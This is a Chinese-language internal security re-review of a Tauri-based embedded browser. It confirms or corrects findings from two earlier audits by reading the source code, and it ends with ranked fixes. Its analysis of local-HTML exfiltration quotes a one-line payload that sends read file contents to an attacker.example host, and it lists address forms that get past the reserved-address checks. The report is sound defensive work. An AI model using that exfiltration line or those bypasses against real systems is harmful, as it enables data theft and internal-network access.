# tao-browser 安全复审报告（综合复核）

- 基线：taomni `security/browser-audit-20261219 @ 641e13b61`（= `main @ 2cda7afb1` + 两份既有审计文档，代码未变）。
- 输入：`docs-issue/tao-browser-security-audit-20261219.md`（下称「文档A」，H/M 分级）与 `docs-issue/browser-security-audit-20261219.md`（下称「文档B」，V 编号分级）。
- 范围：与两份原始文档一致，`src-tauri/src/browser/**`、`src/components/browser/**`、`src/lib/browser/**`、`src-tauri/src/mobile/desktop/browser.rs`、`src-tauri/capabilities/browser.json`。
- 方法：本轮为**独立复审**，逐条对照两份文档指出的代码位置，重新读取当前仓库源码（而非沿用原文结论）。凡标注「本次复核」的条目均附新读取的代码证据；受时间/篇幅限制未能逐行重读的条目标注「未独立复核」，不代表确认也不代表证伪，仅沿用原文判断，供后续补查。**仍未做运行时 PoC**，结论基于静态代码阅读。

## 一、复核结论总表

| 原编号 | 主题 | 复核结论 | 证据位置 |
|---|---|---|---|
| H1 / V11 | 地址栏伪装：userinfo/导航准入与事件过滤口径不一致 | **确认存在** | `decide.rs:86-130`、`session_driver.rs:19,107,181,206,277,352` |
| H2 / V4 | 保留地址判定为纯字符串匹配，无 IP 段/DNS 解析 | **确认存在** | `policy.rs:66-100` |
| H2 / V5 | 子资源保留地址拦截三平台口径不一致 | **确认存在** | `windows/handlers.rs:516-563`、`linux/view/network.rs:119-160`、`macos/delegates.rs:240-248` |
| H3 / M6 | 本地 HTML：桥仅拦截点击/表单/`window.open`，不拦 `location` 赋值；grant 根为父目录 | **确认存在** | `html_bridge.js:29-64`、`local/grant.rs:294-302`、`local/document.rs:11-30` |
| H4 / V6 | Linux WebKitGTK 未启用沙箱 | **确认存在** | `platform/linux/state.rs:481-483`、`Cargo.toml:514` |
| M1 / V7,V8,V9,V10 | Windows 显式关闭 SmartScreen；下载来源标记/危险类型提示/BiDi 过滤缺口 | **部分确认**（V7/V8 本次复核确认，V9/V10 未独立复核） | `windows/environment.rs:83`、`download/publish.rs:508-520` |
| M2 | Windows/macOS 未禁用 WebRTC | **未独立复核**（本次检索未命中对应实现，需补查） | — |
| M3 / V12 | 下载重定向校验口径 | **确认存在但需更正**：reqwest 自定义重定向策略对**每一跳**调用 `redirect_target_allowed`（scheme/凭据/保留地址），并非文档B所述「跟完整链后才在 transfer.rs 比对」；但 HTTPS→HTTP 降级确实不拦，保留地址检查沿用 H2/V4 的弱实现 | `download/http.rs:29-103`、`download/transfer.rs:313-324` |
| M4 / V13,V14 | macOS 清除站点数据在本次运行无 store/未开视图时直接返回成功，不实际删除 | **确认存在**（macOS，V14）；Windows 侧 V13 **未独立复核** | `macos/environment.rs:366-379` |
| M5 | `browser-*` capability 清单极简，真正的 IPC 授权边界是运行时 `is_trusted_shell_label`（手写代码而非声明式 ACL），`plugin-*` 一律视为可信 | **确认存在** | `capabilities/browser.json`、`service.rs:417-422`、`tauri.conf.json:14`、`lib.rs:293` |
| M7 | 本地 HTML `_net/` 转发仅叠加与 H2/V4 相同的弱保留地址检查 | **确认存在** | `local/transport.rs:22-30` |
| V1 | `get_app_proxy_url` 返回明文代理密码，不校验调用窗口 | **确认存在** | `src-tauri/src/proxy/mod.rs:376-378`、`ResolvedProxy::to_url` |
| V2 | 远程唤起的桌面浏览器窗口仅校验 scheme，不查保留地址，与主壳共用 profile | **确认存在**（本次复核重点项，危害突出） | `mobile/desktop/browser.rs:23-31,101` |
| V17 | 外部协议确认弹窗仅显示 origin+scheme，不显示完整目标 URI | **确认存在** | `PopupConsent.tsx:14-15,40-41` |
| 低危：加密密钥与数据同目录 / V21（部分） | 32 字节密钥与被加密数据同处一个 profile 目录 | **确认存在** | `browser/crypto.rs:1-9` |
| V3,V15,V16,V18,V19,V20,V22,V23,V24 | 本地代理转发器 keep-alive/Connection、WebView2 加固缺口、macOS/Linux 加固缺口、SOCKS5 认证、Windows 符号链接竞态等 | **未独立复核**，沿用原文档结论 | 见原文档 |
| 中低/低危择要（文档A 68-89 行） | 第三方 Cookie 策略、无痕模式、清除非取证级、HTTP 降级 UI、下载文件名 BiDi、保存对话框来源、`download.choose` overwrite、磁盘占满、一次性参数判定、snapshot 越权等 | **未独立复核**，沿用原文档结论 | 见原文档 |

## 二、本次复核重点详情

### 2.1 H1 / V11 —— 导航准入与「已提交 URL」事件过滤口径不一致（确认）

- `platform/decide.rs:86-130` 的 `classify_navigation_url` 只检查 scheme 是否为 `http`/`https` 及 `policy::is_reserved_address`，**不检查 userinfo、不检查长度**，`https://bank.example@evil.example/` 会被判定为 `Allow` 而放行导航。
- 但导航真正发生后，`session_driver.rs` 中 `LoadStarted`（:107）、`LoadCommitted`（:181）、`LoadFinished`（:206）、`NavigationFailed`（:277，仅用于显示失败）均先调用 `validate_web_url`（:19 `safe_notice_url` 同口径），该函数在 `policy.rs:27` 的文档注释明确「凭据…将被拒绝」。于是：
  - 允许导航阶段的放行口径（宽）与事件落账阶段的校验口径（严）**不是同一个函数**（`is_reserved_address` 独立调用 vs `validate_web_url`→内部再查 `is_reserved_address`，且 `validate_web_url` 额外拒绝凭据/控制字符/超长），任何带 userinfo 的 URL 都会被导航放行、却在事件层被 `let Ok(parsed) = validate_web_url(&url) else { return; }` 直接丢弃。
  - 地址栏 `BrowserAddressBar.tsx:61` 取值为 `tab.pendingUrl ?? tab.committedUrl ?? ""`，由于事件被丢弃，这两个字段不会更新为新 URL，页面已经加载到 `evil.example`，地址栏仍停留在旧地址。
- 结论：H1/V11 描述的「地址栏伪装」链路在当前代码中成立，且本次复核进一步定位到根因是**两套校验函数口径不一致**，而非单纯「遗漏校验」。

### 2.2 H2 / V4 —— 保留地址判定缺少 IP 段与 DNS 解析（确认）

`policy.rs:66-100`：
- 仅做主机名字符串比较（精确匹配固定名单 + `127.` 前缀 + 特定环回字符串），**没有**对 `10.0.0.0/8`、`172.16.0.0/12`、`192.168.0.0/16`、`100.64.0.0/10`（CGNAT）、`fd00::/8`、`fe80::/10` 等私网/链路本地网段做判断，也不做 DNS 解析后二次校验 IP，`*.localhost`（非精确匹配 `localhost`/`*.taomni.localhost`/`*.tauri.localhost` 的其他任意子域）、`0.0.0.0`、`[::]`、IPv4-mapped IPv6（`::ffff:127.0.0.1`）均不在判断范围内。
- 该函数被 `decide.rs`、`windows/handlers.rs`、`linux/view/network.rs`、`download/http.rs`、`local/transport.rs` 等几乎所有网络边界复用，是一个**单点弱实现、影响面很广**的问题，与两份原文档的判断一致。

### 2.3 H2 / V5 —— 子资源拦截的平台差异（确认）

- **Windows**：`windows/handlers.rs:516-563` 在 `WebResourceRequested`（请求发出前）对**所有**资源类型（`COREWEBVIEW2_WEB_RESOURCE_CONTEXT_ALL`，含 fetch/XHR/图片/WebSocket 等）调用 `policy::is_reserved_address`，命中则直接返回 403，属于**请求前**拦截，口径与 H2 相同的弱实现。
- **Linux**：`linux/view/network.rs:119-160` 只在 `PolicyDecisionType::Response`（即响应已经回来之后）调用同一检查并 `decision.ignore()`，属于**响应阶段**拦截——请求本身已经发出到目标主机。
- **macOS**：`macos/delegates.rs:240-248` 只注册了 `decidePolicyForNavigationAction` / `decidePolicyForNavigationResponse`，这两个 WKWebView 代理方法仅对**导航**（主框架/子框架文档级跳转）生效，不会对 `fetch`/`XHR`/`<img>`/`WebSocket` 等子资源请求触发——macOS 上子资源层面**没有**与 Windows/Linux 对应的拦截点。
- 三端行为不一致、macOS 缺口最大，与原文档结论一致。

### 2.4 H3 / M6 —— 本地 HTML 预览的数据外泄链路（确认，补充根因细节）

- `LocalHtmlStage.tsx:42` 的 iframe 固定 `sandbox="allow-scripts"`，不含 `allow-same-origin`/`allow-top-navigation`，`local/document.rs:11-30` 的 CSP 为 `default-src 'none'; sandbox allow-scripts; ...; frame-src 'none'; object-src 'none'`，页面脚本运行在不透明源沙箱内。
- `html_bridge.js` 在作者脚本之前注入：捕获 `click`（:56-58）与 `submit`（:59-63）事件并 `stopImmediatePropagation`，重写 `window.open`（:64）——三者都会先经过 `navigate()` 函数（:29-39）做路径穿越/编码检查后再转发给宿主。**但该脚本没有拦截脚本对 `location`/`location.href` 的直接赋值**，也没有拦截 `meta refresh`、`auxclick`。沙箱本身不限制"自导航"（iframe 导航自身，不涉及 `allow-top-navigation`），因此恶意 HTML 内嵌脚本可以：
  1. 通过页面自带的网络桥读取同目录/子目录内的其他文件（grant 根为**父目录**：`local/grant.rs:288-302`，非临时来源一律以被预览文件的父目录为 `ScopedRoot`，而不是仅限该文件本身）；
  2. 直接执行 `location.href = 'https://attacker.example/?d=' + data` 把读到的内容作为查询串发给外部域——这一步没有被 `html_bridge.js` 拦截，也不受 CSP 的 `connect-src`/`frame-src` 限制（那些指令管的是 fetch/XHR/iframe 嵌入，不管顶层或自身的 location 跳转）。
- 结论：H3 描述的"打开恶意本地 HTML 可外泄同目录文件"链路本次复核确认成立，根因是 `html_bridge.js` 的拦截面不完整（只挡点击/表单/`window.open`）。

### 2.5 H4 / V6 —— Linux 沙箱未启用（确认）

- `platform/linux/state.rs:481-483`：创建 `WebContext` 后仅调用 `context.set_automation_allowed(false)` 与 `context.set_spell_checking_enabled(false)`，**没有任何** `set_sandbox_enabled`/`WEBKIT_FORCE_SANDBOX` 相关调用。
- `Cargo.toml:514` 与 `vendor/wry/Cargo.toml:223-229` 均将 `webkit2gtk` 锁定在 `=2.0.2`（`v2_38` 特性），该版本线的 bubblewrap 沙箱**默认关闭**、需要显式开启（这与两份原文档的版本判断一致）。
- 结论：Linux 端渲染进程没有进程级沙箱隔离，确认成立。

### 2.6 M5 —— capability 清单与真实 IPC 授权边界不一致（确认）

- `capabilities/browser.json` 对 `browser-*` 窗口只声明了 `core:default`/`core:event:default`/窗口控制类权限，注释称"远程页面跑在原生 WebKit 视图中，从不接收 Tauri IPC，因此本 capability 只覆盖可信 shell"。
- 但浏览器相关自定义命令的真正授权边界并不是这份 ACL，而是 `service.rs:417-422` 的运行时函数 `is_trusted_shell_label`：
  ```
  label == MAIN_WINDOW || label.starts_with("plugin-") || label.starts_with(DETACHED_PREFIX)
  ```
  其注释自陈："该标签检查加上 commands.rs 里的本地来源检查就是（唯一的）授权边界"，即安全边界是手写的 Rust 判断，而不是声明式 ACL。只要某个 `plugin-*` 窗口被攻破执行任意 JS（例如前述 H3 本地 HTML 逃逸、或某插件渲染器自身的 XSS），即可被判定为"可信 shell"从而调用浏览器全部 IPC 命令。
- `tauri.conf.json:14` 确认 `withGlobalTauri: true`，`lib.rs:293` 确认 `invoke_handler(commands::handle)` 是全局单一入口，支持该设计确实缺少基于窗口的细粒度自定义命令 ACL，只能靠人工维护的标签白名单兜底。

### 2.7 V1 —— `get_app_proxy_url` 明文代理密码（确认）

- `src-tauri/src/proxy/mod.rs:376-378`：
  ```rust
  #[tauri::command]
  pub async fn get_app_proxy_url(state: State<'_, AppState>) -> Result<Option<String>, String> {
      Ok(resolve_default(&state).ok().flatten().map(|p| p.to_url()))
  }
  ```
  该 `#[tauri::command]` 没有 `Window`/`Webview` 参数，不做调用方校验；`ResolvedProxy::to_url()`（:129-150）按设计就是拼出 `http://user:pass@host:port` 形式的、**含明文密码**的 URL 字符串（供 `reqwest::Proxy`/`tauri-plugin-updater` 使用）。只要某窗口能够发起该命令调用（含 M5 所述被信任的 `plugin-*` 标签窗口），即可取得明文代理凭据。

### 2.8 V2 —— 远程唤起的桌面浏览器窗口绕过浏览器子系统全部防护（确认，本次复核认为是综合复核中危害最突出的新增确认项）

- `mobile/desktop/browser.rs:23-31`：`normalize_browser_url` 仅校验长度与空白字符，不做 scheme 白名单外的任何限制（scheme 检查在别处，见下）。
- 关键问题在窗口构建处（:101）：
  ```rust
  .on_navigation(|target| matches!(target.scheme(), "http" | "https"))
  ```
  该窗口是一个使用 `tauri::WebviewUrl::External` 构建的**普通 Tauri WebView**，与 `src-tauri/src/browser/` 整套隔离子系统（代理转发、`is_reserved_address`、权限默认拒绝、下载确认、弹窗拦截等）完全无关；其唯一的导航校验只判断 scheme 是否为 http/https，**不调用 `policy::is_reserved_address`**，不经过代理、无权限默认拒绝、无下载/弹窗防护，且与主应用 shell 共用 profile（含 Cookie/登录态）。
- 该窗口可由移动端/IM 远程触发在桌面端打开（见其所在模块路径 `mobile/desktop`），意味着一个远程指令即可让桌面访问内网/云元数据地址或触发任意无防护的网页加载，是本次复核确认影响面最大的一项。

### 2.9 M3 / V12 —— 下载重定向校验口径（确认，并更正文档B的描述）

- `download/http.rs:29-50`：`build_client` 用 `reqwest::redirect::Policy::custom` 注册了一个回调，该回调在 reqwest **每一跳**重定向发生时都会被调用：先检查跳数是否达到 `MAX_REDIRECT_HOPS=10`，再调用 `redirect_target_allowed(attempt.url())`（:92-103，检查 scheme∈{http,https}、拒绝 userinfo、调用 `is_reserved_address`），不满足就 `attempt.stop()`、不会继续跟随。
- 因此文档B「V12：托管下载器先跟完整重定向链、之后才在 transfer.rs 比对最终 URL，形成盲 SSRF」的描述**与当前代码不符**：保留地址检查是逐跳生效的，不是跟完所有跳转后才检查。`transfer.rs:309-324` 的 `expected_final_url` 比对是**另一个独立机制**，用途是断点续传时确认"这次响应的最终 URL 和上次记录的一致"（防止会话过期被重定向到登录页后仍写入续传数据），不是 SSRF 的防线。
- 但以下两点经本次复核确认依然成立（与文档A的 M3 描述一致）：
  1. `redirect_target_allowed` 不禁止 `https→http` 降级（只检查 scheme 是否属于 http/https 二者之一，不比较与初始请求的 scheme 关系）；
  2. 其保留地址检查复用的仍是 H2/V4 所述的弱 `is_reserved_address`，因此虽然"逐跳检查"本身没有被绕过，但检查的内容本身覆盖面不足（CIDR 段、DNS rebind 后的真实 IP 均不查）。
- 建议后续文档维护者更正 V12 的机制描述，但保留其关于降级与保留地址覆盖不足的结论。

### 2.10 M4 / V14 —— macOS 清除站点数据在无 store 时静默成功（确认）

- `macos/environment.rs:370-379`：
  ```rust
  pub(super) fn clear_site_data(inner: &Arc<PlatformInner>) -> Result<(), BrowserError> {
      let live = !state::view_tabs(inner.id).is_empty();
      let existing = state::store_get(inner.id);
      ...
      if live || existing.is_some() {
          let Some(info) = existing.clone() else { return Ok(()); };
          ... // 实际清除逻辑
      }
      // live == false && existing.is_none() 时直接落到函数尾部 Ok(())，不做任何删除
  }
  ```
  本次应用生命周期内如果用户尚未打开过浏览器视图（`live=false`）且本进程内还没有注册过 store 对象记录（`existing=None`），函数会直接返回 `Ok(())`，但磁盘上 macOS 14+ WebKit 的持久化站点数据（登录态、Cookie）并未被触碰——UI 侧会提示"已清除"，实际未清除。与文档B V14 描述一致，确认成立。

### 2.11 V17 —— 外部协议确认弹窗不显示完整目标地址（确认）

- `PopupConsent.tsx:14-15,40-41`：`protocol` 取自 `notice.action` 的 `protocol:` 前缀部分（即 scheme，如 `vscode`），文案用 `t("browser.protocolAsk", { origin, scheme: protocol + ":" })` 渲染，只传入 `origin` 与 `scheme` 两个字段，**不包含完整目标 URI**（例如 `vscode://vscode.git/clone?url=...` 中的路径/查询参数对用户不可见）。用户据此做出的"始终允许/仅此一次"决定是在信息不完整的情况下做出的。与文档B V17 的该子论点一致；"经 `ShellExecuteW` 打开，白名单含 `vscode:`"一节本次未重新核对调用点，暂不下确认结论。

### 2.12 低危 / V21（部分）—— 静态加密密钥与被加密数据同目录（确认）

- `browser/crypto.rs:1-9` 模块级文档注释明确："敏感浏览器 URL、标题与会话检查点使用每 profile 一把的 32 字节密钥加密，密钥位于 `<data>/browser/private/key`（权限 0600）……密钥永不离开该 profile"。该密钥与被加密的数据（历史记录、checkpoint）处于同一个 profile 目录树下。
- 该设计依赖文件系统权限（0600 + 目录权限）做隔离，但对"整目录被复制"的场景（备份、跨机器迁移、云同步、取证镜像）没有防护——拿到目录就同时拿到密文与密钥。确认与两份原文档中该低危项描述一致。

## 三、本次未独立复核的条目（明确列出，不代表证实或证伪）

受限于本轮时间与篇幅，以下条目**沿用原文档结论**，未重新阅读对应代码，后续如需对外出具最终结论应逐项补查：

- 文档A：M2（Windows/macOS WebRTC 未禁用）、部分 M1（下载危险类型提示、MIME/扩展名一致性、下载频率限制）、「中低/低危（择要）」整段（第三方 Cookie 策略、无痕模式、清除非取证级、HTTP 降级 UI、下载文件名 BiDi 字符、保存对话框来源与多 offer 并发弹窗、`download.choose` 忽略 overwrite 确认、磁盘占满、"匿名"判定可绕过、断点续传弱校验拼接、Windows 外部协议白名单含 `vscode:` 经 `ShellExecuteW`、shell 窗口无导航锁定、钓鱼面 UI）。
- 文档B：V3（本地代理转发 HTTP keep-alive 未加 `Connection: close`）、V9（下载无危险类型提示/大小上限）、V13（Windows `clear_site_data` 环境键提前清除）、V15（本地代理转发器 URL 解析与上游不一致）、V16（Windows WebView2 加固缺口汇总）、V18（macOS 加固缺口：认证挑战、子框架导航覆盖主框架状态等）、V19（Linux 加固缺口：modal 对话框、全屏、WebSQL、ITP）、V20（代理转发器无连接数上限）、V22（Windows `open_no_follow` 未设 `FILE_FLAG_OPEN_REPARSE_POINT`）、V23（断点续传对 Range 200 响应处理）、V24（SOCKS5 带凭据仍接受"无认证"方法）。

以上条目在两份原始文档中本就分别标注"子审计报告，未复核"或缺少独立交叉验证，本报告同样未能在本轮内补齐，**不应被视为已确认**，也不应被视为已排除。

## 四、合并后的修复优先级建议

1. **V2（新发现的最高优先级项）**：远程唤起的桌面浏览器窗口（`mobile/desktop/browser.rs`）补齐与 `src-tauri/src/browser/` 子系统等价的防护——至少接入 `policy::is_reserved_address`/`validate_web_url`，评估是否应改为走统一的浏览器子系统而非独立的 `WebviewUrl::External` 窗口。
2. **H1/V11**：统一导航准入（`classify_navigation_url`）与事件落账（`validate_web_url`）的校验口径，事件被拒绝时应显式处理（取消导航/提示错误），而不是静默丢弃导致地址栏与实际页面不一致。
3. **H2/V4/V5/M3/M7（共享根因）**：重写 `is_reserved_address`，改为解析主机名得到真实 IP（含 DNS 后二次校验，防 rebinding）后按 CIDR 段判断（10/8、172.16/12、192.168/16、100.64/10、fd00::/8、fe80::/10、IPv4-mapped IPv6、`0.0.0.0`/`[::]`、任意 `*.localhost`），并把 macOS 子资源层级的拦截补齐（当前完全缺失）。
4. **H3/M6**：`html_bridge.js` 补齐对 `location`/`location.href`/`meta refresh`/`auxclick` 的拦截，或改为仅允许访问被预览文件自身而非整个父目录；修正 UI 文案与实际权限范围不符的问题。
5. **H4/V6**：Linux 端启用 WebKitGTK bubblewrap 沙箱（`set_sandbox_enabled`/`WEBKIT_FORCE_SANDBOX`），评估升级 `webkitgtk-6.0` 获得强制 PSON 的可行性。
6. **M5**：为自定义浏览器 IPC 命令补充声明式、按窗口细分的 ACL，不要仅依赖 `is_trusted_shell_label` 这一道手写判断；收紧"`plugin-*` 前缀即可信"的假设。
7. **V1**：`get_app_proxy_url` 改为不返回明文密码（或仅返回给确有需要且经过显式来源校验的调用方），并校验调用窗口。
8. **M4/V13,V14**：修正 `clear_site_data` 在无 live view/无 store 记录时的短路逻辑，确保磁盘持久化数据被真正删除，失败时不得报告成功。
9. 其余 M1 剩余点、V17、低危加密密钥同目录等问题按两份原文档已给出的修复方向处理；第三节列出的未独立复核项建议安排下一轮审计或配合实机 PoC 验证后再定稿。

## 五、与原两份文档的关系说明

本报告不替代、不覆盖文档A与文档B，三者共同构成对 tao-browser 的审计记录：文档A/B 提供了更全面的条目清单与各自的分析角度，本报告在此基础上做了一轮独立代码复核，确认了多数高危项成立，补充了 V2、H1 根因、M5 边界机制等细节，并更正了 V12 对重定向校验时机的描述。未独立复核的条目仍需后续投入时间逐项验证，且三份文档均未做运行时 PoC，建议在定级/排期前针对 H1/H3/H4/V1/V2 等确认成立且影响较大的项补充最小可复现实验。
